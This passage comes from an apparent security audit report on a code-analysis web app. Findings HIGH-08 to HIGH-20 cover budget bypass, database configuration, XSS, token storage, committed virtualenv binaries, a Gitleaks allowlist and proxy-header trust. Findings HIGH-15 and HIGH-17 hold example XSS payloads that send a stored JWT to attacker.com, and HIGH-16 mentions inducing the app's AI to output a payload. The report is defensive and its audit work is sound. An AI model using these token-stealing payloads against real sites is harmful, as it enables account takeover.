   - `backend/app/services/budget_service.py`: lines 455–475, 525–545
   - `backend/app/api/routers/chat.py`: line 247
   - `backend/app/api/routers/repositories.py`: line 423
   - `backend/app/services/repository_service.py`: lines 64, 272
   - `backend/app/services/architecture_comparison_service.py`: line 184
   - `backend/app/services/impact_analysis_service.py`: line 414
   - `backend/app/services/change_set_service.py`: line 1346
   - `backend/app/services/retrieval_service.py`: line 19
7. **Relevant Code Evidence**:
   ```python
   # backend/app/services/budget_service.py:456-466
   user_daily_spend = 0.0
   if user_id:
       # [!] Only filters if user_id is passed!
       user_stmt = select(func.coalesce(func.sum(...))).where(ApiUsageLedger.user_id == user_id, ...)
       user_daily_spend = float((await session.execute(user_stmt)).scalar() or 0.0)
   ```
   ```python
   # backend/app/api/routers/chat.py:247
   response_stream = gemini_service.generate_content_stream(prompt=full_prompt, ...)  # [!] user_id is NOT passed!
   ```
8. **Technical Explanation**:
   The budget system defines a strict `$2.00` per-user daily spending limit (`USER_DAILY_SPEND_LIMIT_USD = 2.0`). However, virtually every consumer of `gemini_service` across chat, repository summaries, impact analysis, change set analysis, and embedding generation invokes AI functions without passing `user_id`. As a result, reservations are written to `api_usage_ledger` with `user_id = NULL`. When `get_current_spending(user_id=...)` executes, `user_daily_spend` computes to `$0.00` every time.
9. **Root Cause**: Failure to pass user identity from authenticated request contexts through service layers down to AI reservation calls.
10. **Reproducible Attack Scenario**:
    - A single user runs continuous streaming chat and repository analysis operations totaling $50 in API costs in a single day.
    - Because their `user_id` is never attached to the ledger entries, the user spending cap check evaluates `$0.00 < $2.00` on every single request.
    - The platform incurs unlimited billing costs from the attacker until the global platform cap ($100/day) is hit, causing a total platform shutdown.
11. **Potential Impact**: Financial exploitation; unbounded third-party billing; denial of service for the entire customer base when global caps are reached.
12. **Recommended Remediation**:
    - Require `user_id: uuid.UUID` as a mandatory, non-optional parameter in all `gemini_service` and `BudgetService.reserve_budget` calls.
    - Reject any reservation call where `user_id` is missing or `None`.
13. **Verification Test**: Issue requests exceeding $2.00 in estimated spend with a single user account; verify that the system blocks requests with HTTP 429 / Budget Exceeded.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified via full codebase grep of `gemini_service` call sites).

---

#### Finding HIGH-08 (DB-01): Missing Mandatory TLS/SSL Enforcement in Asyncpg Engine Configuration

1. **Finding ID**: `HIGH-08` (Specialist Ref: `DB-01`)
2. **Vulnerability Name**: Missing Mandatory TLS/SSL Enforcement in Asyncpg Engine Configuration
3. **Severity**: **High**
4. **CWE Classification**: CWE-319 (Cleartext Transmission of Sensitive Information)
5. **CVSS v3.1 Score & Vector**: **7.4** (`CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N`)
6. **Exact Affected File & Line Numbers**: `backend/app/db/database.py`: lines 13–25
7. **Relevant Code Evidence**:
   ```python
   # backend/app/db/database.py:13-25
   engine = create_async_engine(
       settings.DATABASE_URL,
       echo=False,
       pool_pre_ping=True,
       pool_size=settings.DATABASE_POOL_SIZE,
       max_overflow=settings.DATABASE_MAX_OVERFLOW,
       # [!] No connect_args={"ssl": "require"} or sslmode configured!
   )
   ```
8. **Technical Explanation**:
   The SQLAlchemy async engine connects to PostgreSQL via `asyncpg` without configuring SSL/TLS parameters in `connect_args`. Unless explicitly encoded in `DATABASE_URL`, connections default to plaintext unencrypted transport. In cloud deployments (e.g. AWS RDS, GCP Cloud SQL, or external Kubernetes clusters), database traffic—including passwords, user personal information, source code, and auth tokens—travels unencrypted across the network, vulnerable to eavesdropping and man-in-the-middle tampering.
9. **Root Cause**: Omission of mandatory transport layer encryption enforcement in database connection pooling.
10. **Reproducible Attack Scenario**:
    - An attacker with access to internal network infrastructure or VPC traffic performs packet inspection on database port 5432.
    - The attacker intercepts raw SQL queries containing plaintext customer source code, user password hashes, and OAuth tokens.
11. **Potential Impact**: Complete loss of database confidentiality and integrity; interception of credentials in transit.
12. **Recommended Remediation**:
    - Configure `connect_args={"ssl": "require"}` or enforce `sslmode=require` in production `DATABASE_URL`.
    - Validate SSL certificate authority in production environments.
13. **Verification Test**: Connect the backend to a database server that rejects unencrypted connections; verify that the application establishes a verified TLS handshake.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `backend/app/db/database.py`).

---

#### Finding HIGH-09 (DB-02): Unbounded Query Execution & Missing Statement Timeouts Enabling Connection Starvation

1. **Finding ID**: `HIGH-09` (Specialist Ref: `DB-02`)
2. **Vulnerability Name**: Unbounded Query Execution & Missing Statement Timeouts Enabling Connection Starvation
3. **Severity**: **High**
4. **CWE Classification**: CWE-400 (Uncontrolled Resource Consumption), CWE-770 (Allocation of Resources Without Limits)
5. **CVSS v3.1 Score & Vector**: **7.5** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`)
6. **Exact Affected File & Line Numbers**: `backend/app/db/database.py`: lines 13–25
7. **Relevant Code Evidence**:
   ```python
   # backend/app/db/database.py:13-25
   engine = create_async_engine(
       settings.DATABASE_URL,
       echo=False,
       pool_pre_ping=True,
       pool_size=settings.DATABASE_POOL_SIZE,
       max_overflow=settings.DATABASE_MAX_OVERFLOW,
       # [!] Missing statement_timeout, command_timeout, and pool_recycle
   )
   ```
8. **Technical Explanation**:
   The engine does not configure `statement_timeout` or `command_timeout`. When expensive vector similarity searches, large table joins, or unindexed foreign key deletions execute, queries can run indefinitely. Because connection pool size is finite (`pool_size=10`), a few slow or blocking queries consume all available database connections, starving healthcheck probes and all user requests.
9. **Root Cause**: Omission of database statement timeouts and connection recycling parameters.
10. **Reproducible Attack Scenario**:
    - Attacker triggers multiple unindexed vector search or repository deletion queries concurrently.
    - Each query locks database connections for tens of seconds.
    - Connection pool is completely exhausted; subsequent incoming requests fail with connection pool timeout errors.
11. **Potential Impact**: Severe application-wide outage; denial of service.
12. **Recommended Remediation**:
    - Add statement timeouts to `connect_args`: `connect_args={"server_settings": {"statement_timeout": "15000"}}` (15 seconds max).
    - Configure `pool_recycle=1800` and `pool_timeout=10`.
13. **Verification Test**: Execute a slow query exceeding 15 seconds; verify that PostgreSQL terminates the query with a statement timeout exception.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `backend/app/db/database.py`).

---

#### Finding HIGH-10 (DB-03): Missing Foreign Key Indexes Inducing Sequential Table Scans & Cascade Lockout DoS

1. **Finding ID**: `HIGH-10` (Specialist Ref: `DB-03`)
2. **Vulnerability Name**: Missing Foreign Key Indexes Inducing Sequential Table Scans & Cascade Lockout DoS
3. **Severity**: **High**
4. **CWE Classification**: CWE-400 (Resource Exhaustion), CWE-1059 (Incomplete Documentation of Architecture)
5. **CVSS v3.1 Score & Vector**: **7.5** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`)
6. **Exact Affected File & Line Numbers**:
   - `backend/app/models/chunk.py`: lines 18–20
   - `backend/app/models/file.py`: line 14
   - `backend/app/models/chat.py`: lines 16, 32
   - `backend/app/models/budget.py`: lines 74–76
   - `backend/app/models/policy.py`: lines 16, 38
7. **Relevant Code Evidence**:
   ```python
   # backend/app/models/chunk.py:18-20
   # [!] foreign keys lack index=True!
   repository_id = Column(UUID(as_uuid=True), ForeignKey("repositories.id", ondelete="CASCADE"), nullable=False)
   file_id = Column(UUID(as_uuid=True), ForeignKey("files.id", ondelete="CASCADE"), nullable=False)
   ```
8. **Technical Explanation**:
   PostgreSQL does not automatically create indexes on foreign key columns. Key foreign keys—including `chunks.repository_id`, `chunks.file_id`, `files.repository_id`, `chat_messages.session_id`, and `api_usage_ledger.repository_id`—lack database indexes. When a repository or file is deleted, PostgreSQL must execute full sequential scans across millions of rows in `chunks` and `files` while acquiring exclusive table locks to enforce `ON DELETE CASCADE`.
9. **Root Cause**: Omission of indexes on foreign key columns across child tables.
10. **Reproducible Attack Scenario**:
    - A repository with 50,000 chunks is deleted by a user.
    - PostgreSQL locks the `chunks` table while performing an exhaustive sequential scan to resolve foreign key constraints.
    - All concurrent read and write queries to `chunks` across all users are blocked, freezing the database.
11. **Potential Impact**: Global database lockup; high latency spikes; service unavailability.
12. **Recommended Remediation**:
    - Add an Alembic migration creating indexes on all foreign key columns:
      `CREATE INDEX ix_chunks_repository_id ON chunks(repository_id);`
      `CREATE INDEX ix_chunks_file_id ON chunks(file_id);`
      `CREATE INDEX ix_files_repository_id ON files(repository_id);`
13. **Verification Test**: Run `EXPLAIN ANALYZE DELETE FROM repositories WHERE id = ...;` and verify that plan uses index scans on child foreign keys rather than sequential scans.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in models and Alembic migration scripts).

---

#### Finding HIGH-11 (DB-04): Missing pgvector Index on Code Embeddings Causing Full-Table Exhaustive Vector Scans

1. **Finding ID**: `HIGH-11` (Specialist Ref: `DB-04`)
2. **Vulnerability Name**: Missing pgvector Index on Code Embeddings Causing Full-Table Exhaustive Vector Scans
3. **Severity**: **High**
4. **CWE Classification**: CWE-400 (Uncontrolled Resource Consumption)
5. **CVSS v3.1 Score & Vector**: **7.5** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`)
6. **Exact Affected File & Line Numbers**:
   - `backend/alembic/versions/e537dc4a9e93_add_pgvector_and_embeddings.py`: lines 24–36
   - `backend/app/models/chunk.py`: line 28
7. **Relevant Code Evidence**:
   ```python
   # backend/alembic/versions/e537dc4a9e93_add_pgvector_and_embeddings.py:28-32
   op.add_column('chunks', sa.Column('embedding', pgvector.sqlalchemy.Vector(768), nullable=True))
   # [!] Vector column added WITHOUT creating an HNSW or IVFFlat index!
   ```
8. **Technical Explanation**:
   The migration adding the 768-dimensional `embedding` column does not create an Approximate Nearest Neighbor index (such as `HNSW` or `IVFFlat`). Every semantic code search query (`embedding.cosine_distance(query_vector)`) forces PostgreSQL to execute a full sequential vector scan calculating cosine distance against every single chunk in the database. As database size grows, query latency degrades from milliseconds to minutes, consuming 100% database CPU.
9. **Root Cause**: Omission of vector indexing on pgvector embedding column.
10. **Reproducible Attack Scenario**:
    - Attacker executes 10 parallel semantic search queries via `POST /chat/ask`.
    - Each query scans hundreds of thousands of high-dimensional vectors sequentially.
    - Database CPU spikes to 100%, causing query timeouts across the entire platform.
11. **Potential Impact**: Database CPU exhaustion; inability to perform semantic retrieval; application denial of service.
12. **Recommended Remediation**:
    - Create an HNSW index on the vector column:
      `CREATE INDEX ix_chunks_embedding_hnsw ON chunks USING hnsw (embedding vector_cosine_ops) WITH (m = 16, ef_construction = 64);`
13. **Verification Test**: Run `EXPLAIN ANALYZE` on a vector similarity query; verify that an `Index Scan using ix_chunks_embedding_hnsw` is performed instead of a `Seq Scan`.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in migration script `e537dc4a9e93`).

---

#### Finding HIGH-12 (DB-06): Financial Audit Ledger Destruction via `ON DELETE CASCADE` on `ApiUsageLedger.repository_id`

1. **Finding ID**: `HIGH-12` (Specialist Ref: `DB-06`)
2. **Vulnerability Name**: Financial Audit Ledger Destruction via `ON DELETE CASCADE` on `ApiUsageLedger.repository_id`
3. **Severity**: **High**
4. **CWE Classification**: CWE-404 (Improper Resource Shutdown or Release), CWE-778 (Insufficient Logging)
5. **CVSS v3.1 Score & Vector**: **7.7** (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H`)
6. **Exact Affected File & Line Numbers**:
   - `backend/app/models/budget.py`: line 76
   - `backend/alembic/versions/8b4e2f91a5c2_add_api_usage_ledger.py`: line 33
7. **Relevant Code Evidence**:
   ```python
   # backend/app/models/budget.py:76
   # [!] Audit ledger entry is destroyed when repository is deleted!
   repository_id = Column(UUID(as_uuid=True), ForeignKey("repositories.id", ondelete="CASCADE"), nullable=True)
   ```
8. **Technical Explanation**:
   The financial spending ledger `api_usage_ledger` is the source of truth for billable AI API expenditure and quota enforcement. It defines `repository_id` with `ondelete="CASCADE"`. When a user deletes a repository, all associated ledger entries are permanently erased from the database. A malicious user can consume large amounts of expensive AI services on a repository and then simply delete the repository, purging all records of their spending and escaping billing attribution.
9. **Root Cause**: Applying cascaded destruction to financial audit and compliance records.
10. **Reproducible Attack Scenario**:
    - A user generates $50 of LLM chat and embedding queries against Repository X.
    - To avoid billing charges or reset their quota, the user sends `DELETE /repositories/{id}`.
    - PostgreSQL cascades the deletion to `api_usage_ledger`, permanently removing all ledger rows.
    - Platform billing reconciliation scripts find zero record of the incurred costs.
11. **Potential Impact**: Complete loss of financial audit trail; untraceable infrastructure costs; billing fraud.
12. **Recommended Remediation**:
    - Change foreign key constraint to `ondelete="SET NULL"`.
    - Make `repository_id` nullable so historical financial records remain intact when projects are deleted.
13. **Verification Test**: Create a ledger record for a repository, delete the repository, and verify that the ledger entry persists with `repository_id = NULL`.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `backend/app/models/budget.py`).

---

#### Finding HIGH-13 (DB-07): Plaintext Storage of GitHub OAuth Access Tokens and Customer Source Code at Rest

1. **Finding ID**: `HIGH-13` (Specialist Ref: `DB-07`)
2. **Vulnerability Name**: Plaintext Storage of GitHub OAuth Access Tokens and Customer Source Code at Rest
3. **Severity**: **High**
4. **CWE Classification**: CWE-311 (Missing Encryption of Sensitive Data), CWE-312 (Cleartext Storage of Sensitive Information)
5. **CVSS v3.1 Score & Vector**: **7.5** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`)
6. **Exact Affected File & Line Numbers**:
   - `backend/app/models/user.py`: line 16
   - `backend/app/models/file.py`: line 20
   - `backend/app/models/chunk.py`: line 26
7. **Relevant Code Evidence**:
   ```python
   # backend/app/models/file.py:20
   content = Column(Text, nullable=True)  # [!] Proprietary source code stored in plaintext
   ```
   ```python
   # backend/app/models/chunk.py:26
   content = Column(Text, nullable=False) # [!] Unencrypted code chunks
   ```
8. **Technical Explanation**:
   All extracted customer source code files and decomposed AST chunks are stored as plaintext in the database (`files.content`, `chunks.content`). Furthermore, while a migration utility exists in `credential_crypto.py` for encrypting `User.github_access_token`, the database schema itself stores the column as raw `String` without enforcing encryption constraints or encrypting historical rows. Anyone with read access to a database backup, replica, or dump gains unencrypted access to proprietary customer source code.
9. **Root Cause**: Absence of database-level encryption-at-rest or column-level envelope encryption for customer IP.
10. **Reproducible Attack Scenario**:
    - An attacker gains access to a database snapshot, backup volume, or compromised replica.
    - The attacker extracts the `files` and `chunks` tables, recovering full source code trees for all customer projects without requiring decryption keys.
11. **Potential Impact**: Mass exposure of customer intellectual property, proprietary algorithms, and trade secrets.
12. **Recommended Remediation**:
    - Implement PostgreSQL Transparent Data Encryption (TDE) or cloud volume encryption (e.g. AWS KMS).
    - Apply column-level encryption for high-sensitivity data.
13. **Verification Test**: Inspect database dump file; verify that sensitive code and tokens cannot be read in plaintext.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in models).

---

#### Finding HIGH-14 (DB-08): Breaking Schema Migration on Existing Data: Non-Nullable Columns Without Server Defaults

1. **Finding ID**: `HIGH-14` (Specialist Ref: `DB-08`)
2. **Vulnerability Name**: Breaking Schema Migration on Existing Data: Non-Nullable Columns Without Server Defaults
3. **Severity**: **High**
4. **CWE Classification**: CWE-670 (Always-Incorrect Control Flow Implementation), CWE-703 (Improper Check or Handling of Exceptional Conditions)
5. **CVSS v3.1 Score & Vector**: **7.5** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`)
6. **Exact Affected File & Line Numbers**:
   - `backend/alembic/versions/c91a3e84bf01_add_pricing_version_to_api_usage_ledger.py`: lines 20–25
   - `backend/alembic/versions/e2f3a4b5c6d7_add_request_hash_to_api_usage_ledger.py`: lines 20–25
   - `backend/alembic/versions/d1e2f3a4b5c6_add_idempotency_key_to_api_usage_ledger.py`: lines 20–25
7. **Relevant Code Evidence**:
   ```python
   # backend/alembic/versions/c91a3e84bf01:21-22
   # [!] Adding nullable=False without server_default on existing table will crash on upgrade!
   op.add_column('api_usage_ledger', sa.Column('pricing_version', sa.String(length=32), nullable=False))
   ```
8. **Technical Explanation**:
   Multiple Alembic migrations add `nullable=False` columns to populated tables without specifying a `server_default`. If these migrations run against an existing database containing historical rows in `api_usage_ledger`, PostgreSQL immediately rejects the DDL statement with `column "pricing_version" contains null values`, aborting the deployment and crashing container startup.
9. **Root Cause**: Adding non-nullable columns without backfill defaults in database migrations.
10. **Reproducible Attack Scenario**:
    - Platform runs with active users; `api_usage_ledger` contains thousands of rows.
    - Operator deploys application update; container runs `alembic upgrade head`.
    - PostgreSQL aborts migration; container fails startup healthchecks and enters CrashLoopBackOff.
11. **Potential Impact**: Complete deployment failure, prolonged production outage during release.
12. **Recommended Remediation**:
    - Modify migrations to follow a safe 3-step pattern:
      1. Add column with `nullable=True`.
      2. Backfill existing rows with default value.
      3. Alter column to `nullable=False`.
13. **Verification Test**: Populate table with mock data, run `alembic upgrade head`, and verify zero migration errors.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in Alembic version files).

---

#### Finding HIGH-15 (FRONT-01): Stored Cross-Site Scripting via Unsanitized Repository Summary in `dangerouslySetInnerHTML`

1. **Finding ID**: `HIGH-15` (Specialist Ref: `FRONT-01`)
2. **Vulnerability Name**: Stored Cross-Site Scripting (XSS) via Unsanitized Repository Summary in `dangerouslySetInnerHTML`
3. **Severity**: **High**
4. **CWE Classification**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
5. **CVSS v3.1 Score & Vector**: **8.0** (`CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:U/C:H/I:H/A:H`)
6. **Exact Affected File & Line Numbers**: `app/repository/[id]/page.tsx`: line 567
7. **Relevant Code Evidence**:
   ```tsx
   // app/repository/[id]/page.tsx:565-568
   {repo.summary ? (
     <div className="prose prose-invert max-w-none text-[14px]">
       {/* [!] Direct unescaped HTML injection into the DOM */}
       <div dangerouslySetInnerHTML={{ __html: repo.summary.replace(/\n/g, '<br/>') }} />
     </div>
   ) : ...}
   ```
8. **Technical Explanation**:
   In `app/repository/[id]/page.tsx`, the repository summary `repo.summary` is rendered using React's `dangerouslySetInnerHTML` with only `.replace(/\n/g, '<br/>')`. The summary is generated from repository files (README, code comments) or provided by the LLM. If a repository contains an XSS payload (e.g. `<img src=x onerror="fetch('https://attacker.com/?t='+localStorage.getItem('token'))">`), the payload is stored in the database and executed whenever any user views the repository overview.
9. **Root Cause**: Use of `dangerouslySetInnerHTML` on untrusted external and model-generated strings without HTML sanitization.
10. **Reproducible Attack Scenario**:
    - Attacker creates a public GitHub repository or ZIP archive with a README containing an XSS payload.
    - Victim imports the repository and navigates to the repository overview page.
    - The browser executes the payload, which reads `localStorage.getItem("token")` and exfiltrates the user's JWT to an attacker-controlled endpoint.
11. **Potential Impact**: User account takeover; credential theft; execution of malicious API actions in victim's browser session.
12. **Recommended Remediation**:
    - Remove `dangerouslySetInnerHTML` and render the summary with standard React markdown components (e.g. `react-markdown` with `rehype-sanitize`).
    - If HTML rendering is required, sanitize through `DOMPurify.sanitize(repo.summary)`.
13. **Verification Test**: Inject `<img src=x onerror=alert(1)>` into repository summary; verify that the script is stripped and not executed.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `app/repository/[id]/page.tsx`).

---

#### Finding HIGH-16 (FRONT-02): Client-Side DOM XSS and Vulnerable DOMPurify Dependency in Chat PDF Export

1. **Finding ID**: `HIGH-16` (Specialist Ref: `FRONT-02`)
2. **Vulnerability Name**: Client-Side DOM XSS and Vulnerable DOMPurify Dependency in Chat PDF Export (`html2pdf.js`)
3. **Severity**: **High**
4. **CWE Classification**: CWE-79 (Cross-Site Scripting), CWE-1395 (Dependency with Vulnerable Components)
5. **CVSS v3.1 Score & Vector**: **7.6** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N`)
6. **Exact Affected File & Line Numbers**: `components/repository/ChatMessage.tsx`: lines 155–174
7. **Relevant Code Evidence**:
   ```tsx
   // components/repository/ChatMessage.tsx:161-164
   const container = document.createElement('div');
   // [!] Raw unescaped chat text injected into container DOM
   container.innerHTML = `
     <h2 style="margin-bottom: 20px; font-size: 18px;">CodeBase AI - Chat Export</h2>
     <div style="font-size: 14px; line-height: 1.6;">${formattedText}</div>
   `;
   html2pdf().set(opt).from(container).save();
   ```
8. **Technical Explanation**:
   When exporting a chat message to PDF, `ChatMessage.tsx` creates an off-screen `div` and assigns `container.innerHTML` using `formattedText`. The formatting only replaces `**` and backticks, leaving all HTML tags intact. When `html2pdf.js` parses the container, it mounts it in the active DOM window, executing any `<img src=x onerror=...>` or `<svg onload=...>` scripts in the message. Furthermore, `html2pdf.js` bundles an outdated version of `dompurify` (`<=3.4.16`) affected by multiple bypass advisories (`GHSA-55q2-fjhq-7xh7`).
9. **Root Cause**: Injecting unescaped user and AI text into `innerHTML` prior to running DOM rendering utilities.
10. **Reproducible Attack Scenario**:
    - An attacker induces the AI to output an HTML payload (or pastes one into chat).
    - The user clicks "Export to PDF".
    - `container.innerHTML` renders the payload, executing the script in the context of the user's session before generating the PDF.
11. **Potential Impact**: Client-side code execution; session token exfiltration.
12. **Recommended Remediation**:
    - Escape all HTML special characters (`&`, `<`, `>`, `"`, `'`) before template interpolation.
    - Avoid `html2pdf.js` DOM parsing or upgrade upstream sanitizers.
13. **Verification Test**: Trigger PDF export on a chat containing `<img src=x onerror=...>`; verify that the script is neutralized.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `components/repository/ChatMessage.tsx`).

---

#### Finding HIGH-17 (FRONT-03): Insecure Storage of JWT Access Token in `localStorage` Lacking `HttpOnly` Isolation

1. **Finding ID**: `HIGH-17` (Specialist Ref: `FRONT-03`)
2. **Vulnerability Name**: Insecure Storage of JWT Access Token in `localStorage` Lacking `HttpOnly` Isolation
3. **Severity**: **High**
4. **CWE Classification**: CWE-922 (Insecure Storage of Sensitive Information), CWE-522 (Insufficiently Protected Credentials)
5. **CVSS v3.1 Score & Vector**: **7.4** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N`)
6. **Exact Affected File & Line Numbers**:
   - `lib/api.ts`: lines 50–58
   - `app/login/page.tsx`: line 54
7. **Relevant Code Evidence**:
   ```typescript
   // lib/api.ts:50-53
   export const getToken = (): string | null => {
     if (typeof window === "undefined") return null;
     return localStorage.getItem("token"); // [!] Accessible to any JavaScript executing in the origin
   };
   ```
8. **Technical Explanation**:
   Authentication tokens are stored in browser `localStorage` under the key `"token"`. Any script executing in the browser origin—including scripts injected via FRONT-01, FRONT-02, or third-party npm package compromises—can immediately access `localStorage.getItem("token")` and transmit the credentials to an external server. The backend already supports setting `HttpOnly` cookies during login, but the frontend ignores cookies and persists tokens in `localStorage`.
9. **Root Cause**: Storing long-lived authentication tokens in unprivileged web storage instead of `HttpOnly`, `SameSite` cookies.
10. **Reproducible Attack Scenario**:
    - Attacker triggers any minor XSS vulnerability on the frontend.
    - Injected payload executes: `new Image().src="https://attacker.com/steal?t="+localStorage.getItem("token")`.
    - Attacker receives full valid JWT and impersonates the victim until token expiration.
11. **Potential Impact**: Complete session theft; persistent account hijacking.
12. **Recommended Remediation**:
    - Migrate token handling entirely to `HttpOnly`, `Secure`, `SameSite=Lax` cookies.
    - Remove `localStorage.setItem("token", ...)` from all client login handlers.
13. **Verification Test**: Execute `console.log(localStorage.getItem("token"))` in browser console; verify that no token is present and all authentication operates via ambient `HttpOnly` cookies.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `lib/api.ts`).

---

#### Finding HIGH-18 (INFRA-02): 7,656 Tracked Virtualenv Files Committed to Git & Executed by Git Hooks

1. **Finding ID**: `HIGH-18` (Specialist Ref: `INFRA-02`)
2. **Vulnerability Name**: 7,656 Tracked Virtualenv Files Committed to Git & Executed by Git Hooks
3. **Severity**: **High**
4. **CWE Classification**: CWE-506 (Embedded Malicious Code), CWE-829 (Inclusion of Functionality from Untrusted Sphere)
5. **CVSS v3.1 Score & Vector**: **7.8** (`CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`)
6. **Exact Affected File & Line Numbers**:
   - Repository Root / `backend/venv/`: 7,656 tracked files
   - `.githooks/pre-commit`: lines 37–43
7. **Relevant Code Evidence**:
   ```bash
   # .githooks/pre-commit:37-43
   elif [ -f "$PROJECT_ROOT/backend/venv/bin/python" ]; then
       SCANNER_FOUND=1
       # [!] Executes pre-compiled binary wrapper committed to repository!
       if ! "$PROJECT_ROOT/backend/venv/bin/python" "$PROJECT_ROOT/scripts/secret_scan.py" --staged; then
           ...
   ```
8. **Technical Explanation**:
   The entire Python virtual environment (`backend/venv/`, containing 7,656 tracked files and 3,256 compiled binary shared objects, DLLs, and executables) was committed to the Git repository. Furthermore, `.githooks/pre-commit` explicitly falls back to executing `$PROJECT_ROOT/backend/venv/bin/python`. An external contributor or compromised branch could commit a trojanized binary or modified `.pyc` file inside `backend/venv/`. When a developer clones the repository and runs `git commit`, the hook executes the unvetted binary with local user privileges.
9. **Root Cause**: Committing environment build artifacts and binaries to version control, coupled with automated execution in pre-commit hooks.
10. **Reproducible Attack Scenario**:
    - Attacker submits a pull request that subtly alters a binary inside `backend/venv/bin/python`.
    - Developer checks out the branch and makes a commit.
    - `.githooks/pre-commit` runs the modified binary, executing arbitrary shell commands on developer's workstation.
11. **Potential Impact**: Developer workstation compromise; supply chain poison; massive repository bloat.
12. **Recommended Remediation**:
    - Remove `backend/venv/` from Git tracking: `git rm -r --cached backend/venv`.
    - Add `backend/venv/` and `venv/` to `.gitignore`.
    - Update `.githooks/pre-commit` to strictly invoke system `python3` or fail closed.
13. **Verification Test**: Run `git ls-files backend/venv`; verify that 0 files are tracked.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified via `git ls-files backend/venv | wc -l`).

---

#### Finding HIGH-19 (INFRA-03): Gitleaks Path Allowlist Silently Bypasses Secret Scanning for `.env` Files

1. **Finding ID**: `HIGH-19` (Specialist Ref: `INFRA-03`)
2. **Vulnerability Name**: Gitleaks Path Allowlist Silently Bypasses Secret Scanning for `.env` Files
3. **Severity**: **High**
4. **CWE Classification**: CWE-778 (Insufficient Logging), CWE-1059 (Incomplete Documentation of Architecture)
5. **CVSS v3.1 Score & Vector**: **7.5** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`)
6. **Exact Affected File & Line Numbers**: `.gitleaks.toml`: lines 7–16
7. **Relevant Code Evidence**:
   ```toml
   # .gitleaks.toml:7-16
   [allowlist]
   description = "Allowlist build artifacts, package dependencies..."
   paths = [
       '''^\.next/''',
       '''^node_modules/''',
       '''^backend/venv/''',
       '''^backend/\.env$''',   # [!] Silently skips secret scanning on .env!
       '''^\.env\.local$''',    # [!] Silently skips secret scanning on .env.local!
       '''^\.env$''',           # [!] Silently skips secret scanning on root .env!
   ]
   ```
8. **Technical Explanation**:
   In `.gitleaks.toml`, the allowlist explicitly ignores files matching `^\.env$`, `^backend/\.env$`, and `^\.env\.local$`. While `.env` files should be ignored by `.gitignore`, developers frequently stage files accidentally with `git add -A`. Because Gitleaks explicitly ignores these files, if a developer accidentally commits a `.env` file containing live Google Gemini API keys, GitHub PATs, or PostgreSQL production passwords, Gitleaks will report zero findings and allow the commit into Git history.
9. **Root Cause**: Misconfiguring secret scanner allowlists to ignore the exact files most likely to contain credentials.
10. **Reproducible Attack Scenario**:
    - Developer accidentally creates `backend/.env` with production keys and stages it.
    - Pre-commit hook runs `gitleaks protect`.
    - Gitleaks bypasses `backend/.env` due to the allowlist rule.
    - The commit is pushed to GitHub, leaking production secrets.
11. **Potential Impact**: Undetected leakage of production credentials and API keys in Git history.
12. **Recommended Remediation**:
    - Remove all `.env*` paths from `[allowlist]` in `.gitleaks.toml`.
    - Enforce file rejection via pre-commit hooks that abort immediately if any `.env` file (other than `.env.example`) is staged.
13. **Verification Test**: Stage a dummy `.env` file with a test secret; verify that Gitleaks blocks the commit.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `.gitleaks.toml`).

---

#### Finding HIGH-20 (INFRA-04): Uvicorn Production Entrypoint Trusts Forwarded Headers from All Remote Clients

1. **Finding ID**: `HIGH-20` (Specialist Ref: `INFRA-04`)
2. **Vulnerability Name**: Uvicorn Production Entrypoint Trusts Forwarded Headers from All Remote Clients
3. **Severity**: **High**
4. **CWE Classification**: CWE-290 (Authentication Bypass by Spoofing), CWE-345 (Insufficient Verification of Data Authenticity)
5. **CVSS v3.1 Score & Vector**: **7.5** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N`)
6. **Exact Affected File & Line Numbers**: `backend/Dockerfile`: line 53
7. **Relevant Code Evidence**:
   ```dockerfile
   # backend/Dockerfile:53
   CMD ["uvicorn", "app.main:app", "--host", "0.0.0.0", "--port", "8000", "--proxy-headers", "--forwarded-allow-ips=*"]
   # [!] Blindly trusts X-Forwarded-For and X-Forwarded-Proto from ANY client IP
   ```
8. **Technical Explanation**:
   The production Docker entrypoint starts Uvicorn with `--proxy-headers` and `--forwarded-allow-ips=*`. This instructs Uvicorn to blindly trust headers like `X-Forwarded-For` and `X-Forwarded-Proto` from any incoming IP address. If the backend is directly exposed or if an upstream proxy does not strip spoofed client headers, an attacker can set `X-Forwarded-For: 127.0.0.1` to spoof client IP addresses (bypassing IP-based access controls and rate limiters) or set `X-Forwarded-Proto: https` to bypass protocol security checks.
9. **Root Cause**: Wildcard configuration of trusted proxy IPs in container startup command.
10. **Reproducible Attack Scenario**:
    - Attacker sends HTTP requests with header `X-Forwarded-For: 10.0.0.1`.
    - Audit logs and rate limiters record client IP as `10.0.0.1`.
    - Attacker rotates headers on every request, completely evading IP-based rate limiting.
